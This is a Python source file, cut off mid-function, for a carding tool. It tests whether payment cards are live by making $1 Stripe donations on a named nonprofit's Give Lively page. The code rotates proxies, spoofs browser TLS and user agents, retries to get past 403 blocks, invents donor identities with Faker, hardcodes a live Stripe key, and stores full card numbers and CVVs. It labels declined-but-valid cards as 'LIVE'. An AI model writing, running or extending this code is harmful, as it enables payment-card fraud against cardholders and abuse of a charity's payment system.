import requests, json, re, time, uuid, base64, threading, queue, os, sqlite3, ssl, random
from urllib.parse import urlencode
from faker import Faker
import random as random_module
from datetime import datetime
import sys

fake = Faker()

# ====================== SSL/TLS FINGERPRINTING ======================
class BrowserLikeSSLAdapter(requests.adapters.HTTPAdapter):
    """Custom SSL context to mimic browser"""
    def init_poolmanager(self, *args, **kwargs):
        # Create SSL context that mimics Chrome
        ctx = ssl.create_default_context()
        ctx.set_ciphers(':'.join([
            'ECDHE+AESGCM',
            'ECDHE+CHACHA20',
            'DHE+AESGCM',
            'DHE+CHACHA20',
            'ECDH+AESGCM',
            'DH+AESGCM',
            'RSA+AESGCM',
            '!aNULL',
            '!eNULL',
            '!MD5',
            '!DSS'
        ]))
        ctx.options |= ssl.OP_NO_TLSv1 | ssl.OP_NO_TLSv1_1  # Disable old TLS
        ctx.minimum_version = ssl.TLSVersion.TLSv1_2
        kwargs['ssl_context'] = ctx
        return super().init_poolmanager(*args, **kwargs)

# ====================== ROTATING USER AGENTS ======================
USER_AGENTS = [
    # Chrome on Windows
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    # Chrome on macOS
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    # Firefox on Windows
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/120.0',
    # Safari on macOS
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15',
    # Edge on Windows
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0',
    # Chrome on Android
    'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36',
    # Chrome on iPhone
    'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/120.0.0.0 Mobile/15E148 Safari/604.1',
]

def get_random_user_agent():
    """Get random user agent"""
    return random.choice(USER_AGENTS)

# ====================== DATABASE MANAGER ======================
class DatabaseManager:
    """Manage proxy database"""
    def __init__(self, db_file='checker.db'):
        self.db_file = db_file
        self.init_database()
    
    def init_database(self):
        """Initialize database"""
        conn = sqlite3.connect(self.db_file)
        cursor = conn.cursor()
        
        # Create proxies table
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS proxies (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                proxy TEXT UNIQUE,
                status TEXT DEFAULT 'active',
                last_used TIMESTAMP,
                success_count INTEGER DEFAULT 0,
                fail_count INTEGER DEFAULT 0,
                created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
            )
        ''')
        
        # Create results table with full card details
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS results (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                card_number TEXT,
                card_last4 TEXT,
                expiry TEXT,
                cvv TEXT,
                status TEXT,
                message TEXT,
                proxy_used TEXT,
                checked_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
            )
        ''')
        
        conn.commit()
        conn.close()
    
    def add_proxy(self, proxy):
        """Add proxy to database"""
        conn = sqlite3.connect(self.db_file)
        cursor = conn.cursor()
        
        try:
            cursor.execute('''
                INSERT OR IGNORE INTO proxies (proxy, status)
                VALUES (?, 'active')
            ''', (proxy,))
            conn.commit()
            return True
        except:
            return False
        finally:
            conn.close()
    
    def add_proxies_bulk(self, proxies):
        """Add multiple proxies"""
        conn = sqlite3.connect(self.db_file)
        cursor = conn.cursor()
        
        added = 0
        for proxy in proxies:
            try:
                cursor.execute('''
                    INSERT OR IGNORE INTO proxies (proxy, status)
                    VALUES (?, 'active')
                ''', (proxy,))
                added += 1
            except:
                pass
        
        conn.commit()
        conn.close()
        return added
    
    def get_working_proxy(self):
        """Get a working proxy with rotation"""
        conn = sqlite3.connect(self.db_file)
        cursor = conn.cursor()
        
        # Get active proxy with least recent use and highest success rate
        cursor.execute('''
            SELECT proxy FROM proxies 
            WHERE status = 'active' 
            ORDER BY last_used ASC, (success_count * 1.0 / (success_count + fail_count + 1)) DESC
            LIMIT 1
        ''')
        
        result = cursor.fetchone()
        if result:
            proxy = result[0]
            # Update last_used
            cursor.execute('''
                UPDATE proxies 
                SET last_used = CURRENT_TIMESTAMP 
                WHERE proxy = ?
            ''', (proxy,))
            conn.commit()
            conn.close()
            return proxy
        
        conn.close()
        return None
    
    def mark_proxy_failed(self, proxy):
        """Mark proxy as failed"""
        conn = sqlite3.connect(self.db_file)
        cursor = conn.cursor()
        
        cursor.execute('''
            UPDATE proxies 
            SET fail_count = fail_count + 1,
                status = CASE 
                    WHEN fail_count >= 3 THEN 'dead'
                    ELSE 'active'
                END
            WHERE proxy = ?
        ''', (proxy,))
        
        conn.commit()
        conn.close()
    
    def mark_proxy_success(self, proxy):
        """Mark proxy as successful"""
        conn = sqlite3.connect(self.db_file)
        cursor = conn.cursor()
        
        cursor.execute('''
            UPDATE proxies 
            SET success_count = success_count + 1,
                status = 'active'
            WHERE proxy = ?
        ''', (proxy,))
        
        conn.commit()
        conn.close()
    
    def get_proxy_stats(self):
        """Get proxy statistics"""
        conn = sqlite3.connect(self.db_file)
        cursor = conn.cursor()
        
        cursor.execute('SELECT COUNT(*) FROM proxies')
        total = cursor.fetchone()[0]
        
        cursor.execute('SELECT COUNT(*) FROM proxies WHERE status = "active"')
        active = cursor.fetchone()[0]
        
        cursor.execute('SELECT COUNT(*) FROM proxies WHERE status = "dead"')
        dead = cursor.fetchone()[0]
        
        conn.close()
        return {'total': total, 'active': active, 'dead': dead}
    
    def save_result(self, card_data, status, message, proxy_used):
        """Save check result with full card details"""
        num, mm, yy, cvc = card_data
        
        conn = sqlite3.connect(self.db_file)
        cursor = conn.cursor()
        
        cursor.execute('''
            INSERT INTO results (card_number, card_last4, expiry, cvv, status, message, proxy_used)
            VALUES (?, ?, ?, ?, ?, ?, ?)
        ''', (num, num[-4:], f"{mm}/{yy}", cvc, status, message, proxy_used))
        
        conn.commit()
        conn.close()

# ====================== MAIN CHECKER CLASS ======================
class GiveLivelyStripeChecker:
    def __init__(self, use_proxy=True, db_manager=None):
        self.session = requests.Session()
        self.base_url = "https://secure.givelively.org"
        self.donation_url = f"{self.base_url}/donate/trans-families"
        
        # Install custom SSL adapter
        self.session.mount('https://', BrowserLikeSSLAdapter())
        
        # From analysis
        self.stripe_key = "pk_live_GWQnyoQBA8QSySDV4tPMyOgI"
        self.nonprofit_id = "c7b65e07-0903-4b5a-9bf3-c6c286af3277"
        
        # Stats
        self.stats = {
            'total': 0, 'live': 0, 'declined': 0,
            'insufficient': 0, 'cvv_wrong': 0, '3d_secure': 0,
            'proxy_failures': 0, 'retries': 0, 'approved': 0
        }
        
        # Store card data for display
        self.current_card_data = None
        
        # Proxy setup
        self.use_proxy = use_proxy
        self.db_manager = db_manager
        self.current_proxy = None
        self.proxy_failures = 0
        
        # Set initial random user agent
        self.rotate_user_agent()
        
        # Enhanced headers with browser-like values
        self.session.headers.update({
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.9',
            'Accept-Encoding': 'gzip, deflate, br',
            'Cache-Control': 'max-age=0',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1',
            'Sec-Fetch-Dest': 'document',
            'Sec-Fetch-Mode': 'navigate',
            'Sec-Fetch-Site': 'none',
            'Sec-Fetch-User': '?1',
            'Sec-Ch-Ua': '"Not_A Brand";v="8", "Chromium";v="120", "Google Chrome";v="120"',
            'Sec-Ch-Ua-Mobile': '?0',
            'Sec-Ch-Ua-Platform': '"Windows"',
        })
    
    def rotate_user_agent(self):
        """Rotate to random user agent"""
        new_ua = get_random_user_agent()
        self.session.headers.update({'User-Agent': new_ua})
        return new_ua
    
    def human_delay(self, min_seconds=0.5, max_seconds=2.0):
        """Add human-like delay"""
        time.sleep(random.uniform(min_seconds, max_seconds))
    
    def set_proxy_from_string(self, proxy_str):
        """Set proxy from string format"""
        try:
            if ':' in proxy_str:
                parts = proxy_str.split(':')
                if len(parts) == 4:
                    # Format: ip:port:user:pass
                    ip, port, user, password = parts
                    proxy_url = f'http://{user}:{password}@{ip}:{port}'
                    self.session.proxies = {'http': proxy_url, 'https': proxy_url}
                elif len(parts) == 2:
                    # Format: ip:port
                    ip, port = parts
                    proxy_url = f'http://{ip}:{port}'
                    self.session.proxies = {'http': proxy_url, 'https': proxy_url}
                else:
                    # Invalid format
                    return False
                
                self.current_proxy = proxy_str
                return True
        except Exception as e:
            print(f"Proxy setup error: {e}")
            return False
        
        return False
    
    def rotate_proxy(self):
        """Rotate to next available proxy"""
        if self.db_manager:
            proxy = self.db_manager.get_working_proxy()
            if proxy:
                if self.set_proxy_from_string(proxy):
                    # Rotate user agent with proxy
                    self.rotate_user_agent()
                    return True
        return False
    
    def log(self, msg, icon="📝", thread_id=None):
        """Colored logging with thread support"""
        timestamp = datetime.now().strftime("%H:%M:%S")
        colors = {
            "✅": "\033[92m",  # Green
            "❌": "\033[91m",  # Red
            "⚠️": "\033[93m",  # Yellow
            "🔧": "\033[94m",  # Blue
            "💰": "\033[95m",  # Purple
            "💳": "\033[96m",  # Cyan
            "🌐": "\033[93m",  # Yellow
            "📊": "\033[94m",  # Blue
            "🚀": "\033[95m",  # Purple
            "🔍": "\033[96m",  # Cyan
        }
        reset = "\033[0m"
        
        # Add thread identifier if provided
        thread_prefix = f"[T{thread_id}] " if thread_id is not None else ""
        
        if icon in colors:
            print(f"{colors[icon]}[{timestamp}] {thread_prefix}{icon} {msg}{reset}")
        else:
            print(f"[{timestamp}] {thread_prefix}{icon} {msg}")
    
    def extract_csrf_token(self, html):
        """Extract CSRF token from HTML"""
        patterns = [
            r'<meta[^>]+name=["\']csrf-token["\'][^>]+content=["\']([^"\']+)["\']',
            r'csrf-token["\']?\s*[:=]\s*["\']([^"\']+)["\']',
            r'"csrfToken":"([^"]+)"',
            r'window\.csrfToken\s*=\s*["\']([^"\']+)["\']',
            r'"csrf_token":"([^"]+)"',
            r'name="csrf-token"\s+content="([^"]+)"',
        ]
        
        for pattern in patterns:
            match = re.search(pattern, html, re.IGNORECASE)
            if match:
                token = match.group(1)
                return token
        
        # Default fallback token
        return "ODM7PZfLPLHaCshVTtc96amOYcWA2n6BMFLRWoR5TOkWA-Wdj4WdM2M7cWsNQqIcOGn9UN9IMSrW3lFm9d6TGQ"
    
    def get_initial_session(self, max_retries=3, thread_id=None):
        """Get initial session with CSRF token - Enhanced 403 bypass"""
        for attempt in range(max_retries):
            try:
                self.log(f"Getting initial session (attempt {attempt + 1})...", "🌐", thread_id)
                
                # Random delay before request
                self.human_delay(0.3, 1.0)
                
                # Rotate user agent on retry
                if attempt > 0:
                    self.rotate_user_agent()
                
                # Add referer
                headers = {'Referer': self.base_url}
                
                response = self.session.get(self.donation_url, headers=headers, timeout=15)
                
                if response.status_code == 403:
                    self.log(f"403 Forbidden - Applying bypass techniques...", "⚠️", thread_id)
                    self.stats['proxy_failures'] += 1
                    
                    # Try different bypass techniques
                    bypass_attempts = [
                        # Try with different referer
                        lambda: self.session.get(self.donation_url, headers={'Referer': 'https://www.google.com/'}, timeout=15),
                        # Try with no referer
                        lambda: self.session.get(self.donation_url, headers={'Referer': None}, timeout=15),
                        # Try with different accept headers
                        lambda: self.session.get(self.donation_url, headers={'Accept': '*/*'}, timeout=15),
                    ]
                    
                    for bypass in bypass_attempts:
                        try:
                            response = bypass()
                            if response.status_code != 403:
                                self.log(f"403 bypass successful!", "✅", thread_id)
                                break
                        except:
                            continue
                    
                    if response.status_code == 403:
                        # Rotate proxy if available
                        if self.use_proxy and self.db_manager:
                            if self.rotate_proxy():
                                self.log(f"Rotated proxy after 403", "🔄", thread_id)
                                continue
                        return False
                
                if response.status_code != 200:
                    self.log(f"Failed to get initial page: {response.status_code}", "❌", thread_id)
                    if response.status_code in [429, 503]:
                        self.human_delay(2, 5)  # Longer delay for rate limiting
                    continue
                
                html = response.text
                
                # Extract CSRF token
                csrf_token = self.extract_csrf_token(html)
                if not csrf_token:
                    self.log("No CSRF token found, using default", "⚠️", thread_id)
                
                # Update headers with CSRF token
                self.session.headers.update({
                    'X-CSRF-Token': csrf_token,
                    'X-Requested-With': 'XMLHttpRequest',
                })
                
                # Extract any session cookies
                if 'Set-Cookie' in response.headers:
                    cookies = response.headers['Set-Cookie']
                    # Extract datadome if present
                    datadome_match = re.search(r'([^;]+);', cookies)
                    if datadome_match:
                        self.session.headers.update({
                            'Cookie': datadome_match.group(1)
                        })
                
                self.log("Session initialized successfully", "✅", thread_id)
                return True
                
            except Exception as e:
                self.log(f"Session error: {e}", "❌", thread_id)
                if attempt < max_retries - 1:
                    self.human_delay(1, 2)
        
        return False
    
    def create_cart(self, amount=100, thread_id=None):
        """Create donation cart ($1 = 100 cents)"""
        cart_data = {
            "cart_owner": "default",
            "order_tracking_attributes": {
                "utm_source": None,
                "widget_type": False,
                "widget_url": False,
                "referrer_url": "",
                "page_url": None
            },
            "ref_id": None,
            "donation_page_context_id": self.nonprofit_id,
            "donation_page_context_type": "Nonprofit",
            "items_attributes": [{
                "amount": amount,
                "recurring": False,
                "anonymous_to_public": True,
                "nonprofit_id": self.nonprofit_id,
                "dedication_attributes": {
                    "name": "",
                    "email": "",
                    "type": "InHonorOfDedication"
                }
            }]
        }
        
        try:
            self.log(f"Creating cart for ${amount/100:.2f}...", "🛒", thread_id)
            
            # Human delay
            self.human_delay(0.5, 1.5)
            
            response = self.session.post(
                f"{self.base_url}/carts",
                json=cart_data,
                timeout=20
            )
            
            self.log(f"Cart response: {response.status_code}", "📡", thread_id)
            
            # Accept both 200 and 201 as success
            if response.status_code in [200, 201]:
                try:
                    data = response.json()
                    # Try to extract cart ID from response
                    cart_id = None
                    
                    # Try different possible response formats
                    if 'cart' in data and 'id' in data['cart']:
                        cart_id = data['cart']['id']
                    elif 'id' in data:
                        cart_id = data['id']
                    elif 'cart_id' in data:
                        cart_id = data['cart_id']
                    
                    if cart_id:
                        self.log(f"Cart created successfully: {cart_id}", "✅", thread_id)
                        return cart_id
                    else:
                        self.log(f"Cart created but ID not found in response", "⚠️", thread_id)
                        # Try to extract ID from text
                        match = re.search(r'[a-f0-9]{8}-[a-f0-9]{4}-[a-f0-9]{4}-[a-f0-9]{4}-[a-f0-9]{12}', response.text)
                        if match:
                            cart_id = match.group(0)
                            self.log(f"Extracted cart ID from text: {cart_id}", "✅", thread_id)
                            return cart_id
                except Exception as e:
                    self.log(f"Error parsing cart response: {e}", "❌", thread_id)
            
            # Log detailed error
            self.log(f"Cart creation failed: {response.status_code} - Response: {response.text[:200]}", "❌", thread_id)
            return None
                
        except Exception as e:
            self.log(f"Error creating cart: {e}", "❌", thread_id)
            return None
    
    def calculate_fees(self, cart_id, payment_method_type="unknown", thread_id=None):
        """Calculate transaction fees"""
        fee_data = {
            "payment_processor": "stripe",
            "payment_method_type": payment_method_type,
            "donation_page_context_id": self.nonprofit_id,
            "donation_page_context_type": "Nonprofit"
        }
        
        try:
            self.human_delay(0.3, 0.8)
            response = self.session.post(
                f"{self.base_url}/carts/{cart_id}/cart_item_transaction_fees",
                json=fee_data,
                timeout=10
            )
            return response.status_code in [200, 201, 204]
        except:
            return True  # Continue even if fee calculation fails
    
    def get_payment_intent(self, cart_id, thread_id=None):
        """Get payment intent from cart"""
        try:
            self.human_delay(0.3, 0.8)
            response = self.session.get(
                f"{self.base_url}/carts/{cart_id}/payment_intents",
                params={
                    "donation_page_context_id": self.nonprofit_id,
                    "donation_page_context_type": "Nonprofit"
                },
                timeout=10
            )
            return response.status_code in [200, 201]
        except:
            return False
    
    def create_stripe_payment_method(self, card_data, donor_info, thread_id=None):
        """Create Stripe payment method"""
        num, mm, yy, cvc = card_data
        first, last, email = donor_info[:3]
        
        self.log(f"Creating Stripe payment method...", "💳", thread_id)
        
        # Clean year format
        if len(yy) == 2:
            yy = f"20{yy}"
        
        headers = {
            'authority': 'api.stripe.com',
            'accept': 'application/json',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://js.stripe.com',
            'referer': 'https://js.stripe.com/',
            'user-agent': get_random_user_agent(),
        }
        
        data = {
            'type': 'card',
            'billing_details[name]': f"{first} {last}",
            'billing_details[email]': email,
            'billing_details[address][postal_code]': '10001',
            'billing_details[address][country]': 'US',
            'billing_details[address][line1]': '123 Main St',
            'billing_details[address][city]': 'New York',
            'billing_details[address][state]': 'NY',
            'card[number]': num,
            'card[cvc]': cvc,
            'card[exp_month]': mm,
            'card[exp_year]': yy,
            'guid': str(uuid.uuid4()),
            'muid': str(uuid.uuid4()),
            'sid': str(uuid.uuid4()),
            'payment_user_agent': 'stripe.js/c264a67020; stripe-js-v3/c264a67020; card-element',
            'referrer': self.base_url,
            'time_on_page': str(int(time.time() * 1000)),
            'key': self.stripe_key,
        }
        
        try:
            # Human delay
            self.human_delay(1.0, 2.0)
            
            # Use session for proxy support
            if self.use_proxy and self.session.proxies:
                proxies = self.session.proxies
            else:
                proxies = None
            
            response = self.session.post(
                'https://api.stripe.com/v1/payment_methods',
                headers=headers,
                data=urlencode(data),
                timeout=25,
                proxies=proxies
            )
            
            self.log(f"Stripe response: {response.status_code}", "📡", thread_id)
            
            if response.status_code == 200:
                result = response.json()
                pm_id = result.get('id')
                card_info = result.get('card', {})
                last4 = card_info.get('last4', num[-4:])
                brand = card_info.get('brand', 'visa')
                
                self.log(f"Payment method created: {pm_id} ({brand})", "✅", thread_id)
                return {
                    'success': True, 
                    'pm_id': pm_id, 
                    'last4': last4,
                    'brand': brand
                }
            else:
                # Parse error with detailed logging
                try:
                    error_data = response.json()
                    error = error_data.get('error', {})
                    code = error.get('code', '')
                    message = error.get('message', 'Unknown error')
                    decline_code = error.get('decline_code', '')
                    param = error.get('param', '')
                    
                    self.log(f"Stripe error: {code} - {message}", "❌", thread_id)
                    
                    return {
                        'success': False,
                        'error_code': code,
                        'error_message': message,
                        'decline_code': decline_code,
                        'param': param
                    }
                except Exception as json_error:
                    self.log(f"Failed to parse Stripe error: {json_error}", "❌", thread_id)
                    self.log(f"Raw response: {response.text[:200]}", "📄", thread_id)
                    return {
                        'success': False,
                        'error': f'HTTP {response.status_code}: {response.text[:100]}'
                    }
                    
        except requests.exceptions.Timeout:
            self.log("Stripe request timeout", "❌", thread_id)
            return {'success': False, 'error': 'Request timeout'}
        except requests.exceptions.ConnectionError:
            self.log("Stripe connection error - proxy might be blocked", "❌", thread_id)
            return {'success': False, 'error': 'Connection error'}
        except Exception as e:
            self.log(f"Stripe request exception: {str(e)}", "❌", thread_id)
            return {'success': False, 'error': str(e)}
    
    def checkout(self, cart_id, pm_id, donor_info, card_last4, card_brand="visa", thread_id=None):
        """Complete checkout"""
        first, last, email, address, city, zip_code = donor_info
        
        # Ensure brand is lowercase
        card_brand = card_brand.lower()
        
        checkout_data = {
            "checkout": {
                "name": f"{first} {last}",
                "email": email,
                "payment_method_id": pm_id,
                "payment_method_type": card_brand,
                "transaction_fee_covered": False,
                "tip_amount": 0,
                "order_tracking_attributes": {
                    "utm_source": None,
                    "widget_type": False,
                    "widget_url": False,
                    "referrer_url": "",
                    "page_url": None
                },
                "donor_information": {
                    "address": {
                        "street_address": address,
                        "custom_field": "",
                        "administrative_area_level_2": city,
                        "administrative_area_level_1": "NY",  # New York
                        "postal_code": zip_code
                    }
                },
                "answers_attributes": []
            },
            "anonymous_to_public": True,
            "donation_page_context_id": self.nonprofit_id,
            "donation_page_context_type": "Nonprofit",
            "idempotency_key": str(uuid.uuid4())
        }
        
        try:
            self.log(f"Processing checkout...", "💰", thread_id)
            
            # Human delay
            self.human_delay(0.5, 1.5)
            
            # Debug: Log checkout data
            self.log(f"Checkout data: Cart ID: {cart_id}, PM ID: {pm_id}", "🔍", thread_id)
            
            response = self.session.post(
                f"{self.base_url}/carts/{cart_id}/payment_intents/checkout",
                json=checkout_data,
                timeout=25
            )
            
            self.log(f"Checkout response: {response.status_code}", "📡", thread_id)
            
            # Parse response
            try:
                result = response.json()
                return self.parse_checkout_response(result, response.status_code, response.text, thread_id)
            except:
                text = response.text[:500]
                return self.parse_text_response(text, response.status_code, thread_id)
                
        except Exception as e:
            self.log(f"Checkout exception: {str(e)}", "❌", thread_id)
            return {'success': False, 'status': 'error', 'message': str(e)}
    
    def parse_checkout_response(self, result, status_code=200, raw_text="", thread_id=None):
        """Parse checkout response JSON"""
        if not result:
            return {'success': False, 'status': 'no_response', 'message': 'No response'}
        
        # Convert to string for analysis
        result_str = str(result).lower()
        raw_text_lower = raw_text.lower()
        
        # Debug: Show what we received
        self.log(f"Parsing checkout response (status: {status_code})", "🔍", thread_id)
        
        # Check for success indicators
        success_indicators = [
            'thank you', 'success', 'succeeded', 'approved', 
            'completed', 'paid', 'payment_intent', 'captured',
            'confirmation', 'thank', 'donation successful', 'transaction successful'
        ]
        
        for indicator in success_indicators:
            if indicator in result_str or indicator in raw_text_lower:
                return {
                    'success': True,
                    'status': 'approved',
                    'message': '✅ PAYMENT APPROVED - Donation successful!',
                    'icon': '✅✅✅'
                }
        
        # Check for SPECIFIC DECLINE REASONS
        if 'message' in result:
            messages = result['message']
            if isinstance(messages, list):
                for msg in messages:
                    msg_lower = str(msg).lower()
                    
                    # Check for specific decline reasons
                    if 'insufficient' in msg_lower or 'insufficient funds' in msg_lower:
                        return {
                            'success': True,  # Card is LIVE but no funds
                            'status': 'insufficient_funds',
                            'message': '💰 INSUFFICIENT FUNDS - LIVE CARD!',
                            'icon': '💰'
                        }
                    elif 'cvv' in msg_lower or 'security code' in msg_lower:
                        return {
                            'success': True,  # Card exists but CVV wrong
                            'status': 'incorrect_cvv',
                            'message': '🔢 INCORRECT CVV - CARD EXISTS!',
                            'icon': '🔢'
                        }
                    elif 'expired' in msg_lower:
                        return {
                            'success': False,
                            'status': 'expired',
                            'message': '📅 CARD EXPIRED',
                            'icon': '📅'
                        }
                    elif 'declined' in msg_lower:
                        # More specific checks
                        if 'fraud' in msg_lower:
                            return {
                                'success': False,
                                'status': 'fraud',
                                'message': '🛡️ FRAUD DETECTED',
                                'icon': '🛡️'
                            }
                        elif 'lost' in msg_lower or 'stolen' in msg_lower:
                            return {
                                'success': False,
                                'status': 'lost_stolen',
                                'message': '🚫 LOST/STOLEN CARD',
                                'icon': '🚫'
                            }
                        else:
                            return {
                                'success': False,
                                'status': 'declined',
                                'message': '❌ CARD DECLINED',
                                'icon': '❌'
                            }
            elif isinstance(messages, str):
                msg_lower = messages.lower()
                if 'insufficient' in msg_lower:
                    return {
                        'success': True,
                        'status': 'insufficient_funds',
                        'message': '💰 INSUFFICIENT FUNDS - LIVE CARD!',
                        'icon': '💰'
                    }
                elif 'cvv' in msg_lower:
                    return {
                        'success': True,
                        'status': 'incorrect_cvv',
                        'message': '🔢 INCORRECT CVV - CARD EXISTS!',
                        'icon': '🔢'
                    }
                elif 'declined' in msg_lower:
                    return {
                        'success': False,
                        'status': 'declined',
                        'message': '❌ CARD DECLINED',
                        'icon': '❌'
                    }
        
        # Check error field
        if 'error' in result:
            error_msg = str(result.get('error', '')).lower()
            if 'insufficient' in error_msg:
                return {
                    'success': True,
                    'status': 'insufficient_funds',
                    'message': '💰 INSUFFICIENT FUNDS - LIVE CARD!',
                    'icon': '💰'
                }
            elif 'cvv' in error_msg:
                return {
                    'success': True,
                    'status': 'incorrect_cvv',
                    'message': '🔢 INCORRECT CVV - CARD EXISTS!',
                    'icon': '🔢'
                }
            elif 'expired' in error_msg:
                return {
                    'success': False,
                    'status': 'expired',
                    'message': '📅 CARD EXPIRED',
                    'icon': '📅'
                }
            elif 'declined' in error_msg:
                return {
                    'success': False,
                    'status': 'declined',
                    'message': '❌ CARD DECLINED',
                    'icon': '❌'
                }
        
        # Check raw text
        text_checks = [
            ('insufficient', 'insufficient_funds', '💰 INSUFFICIENT FUNDS - LIVE CARD!', '💰', True),
            ('cvv', 'incorrect_cvv', '🔢 INCORRECT CVV - CARD EXISTS!', '🔢', True),
            ('security code', 'incorrect_cvv', '🔢 INCORRECT CVV - CARD EXISTS!', '🔢', True),
            ('expired', 'expired', '📅 CARD EXPIRED', '📅', False),
            ('declined', 'declined', '❌ CARD DECLINED', '❌', False),
            ('invalid', 'invalid', '❌ INVALID CARD', '❌', False),
            ('fraud', 'fraud', '🛡️ FRAUD DETECTED', '🛡️', False),
            ('lost', 'lost_stolen', '🚫 LOST/STOLEN CARD', '🚫', False),
            ('stolen', 'lost_stolen', '🚫 LOST/STOLEN CARD', '🚫', False),
        ]
        
        all_text = result_str + " " + raw_text_lower
        for keyword, status, message, icon, is_live in text_checks:
            if keyword in all_text:
                return {
                    'success': is_live,
                    'status': status,
                    'message': message,
                    'icon': icon
                }
        
        # HTTP status codes
        if status_code == 400:
            return {
                'success': False,
                'status': 'bad_request',
                'message': '⚠️ BAD REQUEST (400) - Check parameters',
                'icon': '⚠️'
            }
        elif status_code == 402:
            return {
                'success': False,
                'status': 'payment_required',
                'message': '💰 PAYMENT REQUIRED - Card declined',
                'icon': '💰'
            }
        elif status_code == 422:
            return {
                'success': False,
                'status': 'unprocessable',
                'message': '⚠️ UNPROCESSABLE ENTITY',
                'icon': '⚠️'
            }
        
        # 200 without success indicators
        if status_code == 200:
            return {
                'success': False,
                'status': 'declined',
                'message': '❌ CARD DECLINED (Unknown reason)',
                'icon': '❌'
            }
        
        # Generic failure
        return {
            'success': False,
            'status': 'failed',
            'message': f'❌ PAYMENT FAILED (HTTP {status_code})',
            'icon': '❌'
        }
    
    def parse_text_response(self, text, status_code, thread_id=None):
        """Parse text/html response"""
        text_lower = text.lower()
        
        if status_code == 200:
            if 'thank' in text_lower or 'success' in text_lower or 'confirmation' in text_lower:
                return {
                    'success': True,
                    'status': 'approved',
                    'message': '✅ PAYMENT APPROVED',
                    'icon': '✅'
                }
            elif 'error' in text_lower or 'declined' in text_lower:
                return {
                    'success': False,
                    'status': 'declined',
                    'message': '❌ CARD DECLINED',
                    'icon': '❌'
                }
        
        # Map status codes
        status_map = {
            400: ('bad_request', '⚠️ BAD REQUEST', '⚠️'),
            401: ('unauthorized', '🔒 UNAUTHORIZED', '🔒'),
            402: ('payment_required', '💰 PAYMENT REQUIRED', '💰'),
            403: ('forbidden', '🚫 FORBIDDEN', '🚫'),
            404: ('not_found', '🔍 NOT FOUND', '🔍'),
            422: ('unprocessable', '⚠️ UNPROCESSABLE', '⚠️'),
            429: ('rate_limited', '⏳ RATE LIMITED', '⏳'),
            500: ('server_error', '💥 SERVER ERROR', '💥'),
        }
        
        if status_code in status_map:
            status, message, icon = status_map[status_code]
            return {'success': False, 'status': status, 'message': message, 'icon': icon}
        
        return {
            'success': False,
            'status': f'http_{status_code}',
            'message': f'❌ HTTP {status_code}',
            'icon': '❌'
        }
    
    def generate_donor_info(self):
        """Generate fake donor information"""
        first = fake.first_name()
        last = fake.last_name()
        email = fake.email()
        address = fake.street_address()
        city = fake.city()
        zip_code = fake.zipcode()
        
        return (first, last, email, address, city, zip_code)
    
    def test_card(self, card_data, thread_id=None):
        """Test a single card"""
        num, mm, yy, cvc = card_data
        self.current_card_data = card_data
        
        self.stats['total'] += 1
        
        # Display FULL card info
        self.log(f"Testing card: {num[:4]} {num[4:8]} {num[8:12]} {num[12:]} | {mm}/{yy} | {cvc}", "💳", thread_id)
        
        # Step 0: Get proxy if needed
        if self.use_proxy and self.db_manager:
            if not self.current_proxy:
                if not self.rotate_proxy():
                    self.log("No working proxies available!", "❌", thread_id)
                    return {
                        'success': False, 
                        'status': 'no_proxy', 
                        'card_data': card_data,
                        'card_last4': num[-4:]
                    }
        
        # Step 1: Get initial session
        max_session_retries = 2
        for session_retry in range(max_session_retries):
            if not self.get_initial_session(thread_id=thread_id):
                if session_retry < max_session_retries - 1:
                    self.log(f"Session failed, retrying... ({session_retry + 1}/{max_session_retries})", "🔄", thread_id)
                    self.human_delay(1, 2)
                    
                    # Rotate proxy on session failure
                    if self.use_proxy and self.db_manager:
                        if self.rotate_proxy():
                            self.log("Rotated proxy after session failure", "🔄", thread_id)
                        else:
                            self.log("No more proxies to rotate to", "❌", thread_id)
                            break
                    continue
                else:
                    return {
                        'success': False, 
                        'status': 'session_failed', 
                        'card_data': card_data,
                        'card_last4': num[-4:]
                    }
            break
        
        # Step 2: Generate donor info
        donor_info = self.generate_donor_info()
        self.log(f"Donor: {donor_info[0]} {donor_info[1]} ({donor_info[2]})", "👤", thread_id)
        
        # Step 3: Create cart
        cart_id = None
        max_cart_retries = 2
        for cart_retry in range(max_cart_retries):
            cart_id = self.create_cart(amount=100, thread_id=thread_id)  # $1.00
            if cart_id:
                break
            elif cart_retry < max_cart_retries - 1:
                self.log(f"Cart creation failed, retrying... ({cart_retry + 1}/{max_cart_retries})", "🔄", thread_id)
                self.human_delay(1, 2)
        
        if not cart_id:
            return {
                'success': False, 
                'status': 'cart_failed', 
                'card_data': card_data,
                'card_last4': num[-4:]
            }
        
        # Step 4: Calculate fees
        self.calculate_fees(cart_id, payment_method_type="unknown", thread_id=thread_id)
        self.calculate_fees(cart_id, payment_method_type="visa", thread_id=thread_id)
        
        # Step 5: Get payment intent
        self.get_payment_intent(cart_id, thread_id=thread_id)
        
        # Step 6: Create Stripe payment method
        pm_result = self.create_stripe_payment_method(card_data, donor_info, thread_id)
        
        if not pm_result.get('success'):
